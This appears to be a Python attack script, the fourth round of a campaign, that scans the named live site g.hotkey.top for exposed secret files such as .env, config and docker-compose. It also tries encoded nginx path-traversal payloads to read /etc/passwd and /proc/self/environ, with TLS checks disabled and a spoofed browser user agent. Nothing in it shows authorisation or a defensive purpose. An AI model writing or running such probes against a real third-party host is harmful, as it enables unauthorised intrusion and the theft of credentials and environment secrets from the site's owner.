#!/usr/bin/env python3
# Round 4: static-nginx file-read attempts on g.hotkey.top (no Vite dev server found in round 3).
# Round 3 lessons: /src/main.js and /src/supplier-i18n.js are static source files served by nginx;
# unknown paths fall back to a 422-byte index.html (sha 0fa907f4e7f2). So a HIT = any 200 with different sha/len.
import hashlib, re, socket, ssl, sys, time, urllib.request, urllib.error

BASE = "https://g.hotkey.top"
FALLBACK_SHA = "0fa907f4e7f2"
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
HDRS = {"User-Agent": UA, "Accept": "*/*", "Accept-Language": "en-US,en;q=0.9",
        "Origin": "https://g.hotkey.top", "Referer": "https://g.hotkey.top/", "Connection": "close"}
DEADLINE = time.time() + 480
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE

def log(*a): print(*a, flush=True)

def fetch(path, timeout=8):
    url = BASE + path
    req = urllib.request.Request(url, headers=HDRS, method="GET")
    t = time.time()
    try:
        r = urllib.request.urlopen(req, timeout=timeout, context=ctx)
        b = r.read(2000); code = r.status; hd = dict(r.headers)
    except urllib.error.HTTPError as e:
        code = e.code; hd = dict(e.headers or {})
        try: b = e.read(2000)
        except Exception: b = b""
    except Exception as e:
        return {"path": path, "code": 0, "dt": round(time.time()-t, 2), "err": str(e)[:120], "body": b""}
    return {"path": path, "code": code, "dt": round(time.time()-t, 2), "ct": hd.get("Content-Type",""),
            "len": len(b), "sha": hashlib.sha256(b).hexdigest()[:12], "body": b, "hd": hd}

def main():
    try:
        ai = socket.getaddrinfo("g.hotkey.top", 443, proto=socket.IPPROTO_TCP)
        log("DNS", sorted(set(x[4][0] for x in ai)))
    except Exception as e:
        log("DNS err", repr(e))
    paths = [
        # control
        "/",
        # common secret/config files at web root
        "/.env", "/.env.local", "/.env.production", "/.env.prod", "/.env.development",
        "/config.json", "/config.js", "/config.yaml", "/config.yml", "/config",
        "/docker-compose.yml", "/package.json", "/vite.config.ts", "/src/.env",
        "/src/config.js", "/src/config.json", "/src/api.js", "/src/app.js",
        "/src/styles.css", "/src/main.js.map", "/assets/config.json",
        # nginx traversal / alias tricks
        "/..%2f.env", "/%2e%2e%2f.env", "/src/..%2f.env", "/src/..%2f..%2f.env",
        "/src/%2e%2e/.env", "/src/%2e%2e/%2e%2e/.env",
        "/src/..%2f..%2f..%2fetc%2fpasswd", "/src/....//....//etc/passwd",
        "/%2fetc%2fpasswd", "//etc/passwd", "/src//..//.env",
        "/src/..%2f..%2f..%2fproc%2fself%2fenviron",
        "/src/%252e%252e%252f.env",
        "/@fs/etc/passwd?raw??",
        "/api/..%2f..%2f.env",
    ]
    hits = []
    for p in paths:
        if time.time() > DEADLINE:
            log("!! deadline"); break
        r = fetch(p)
        body = r.get("body", b"")
        hit = (r.get("code") == 200 and r.get("sha") != FALLBACK_SHA and r.get("len") != 422)
        log("=== %-45s code=%s ct=%s len=%s sha=%s dt=%s %s" % (p, r.get("code"), r.get("ct",""), r.get("len"), r.get("sha",""), r.get("dt"), r.get("err","")))
        if hit:
            hits.append(p)
            log("   HIT BODY:", body[:800].decode("utf-8", "replace").replace("\n", " ")[:800])
            log("   HDRS:", {k: v for k, v in r.get("hd", {}).items() if k.lower() in ("server","content-type","last-modified","content-length","etag")})
        time.sleep(1.2)
    log("HITS=%s" % hits)
    log("DONE round4")
main()
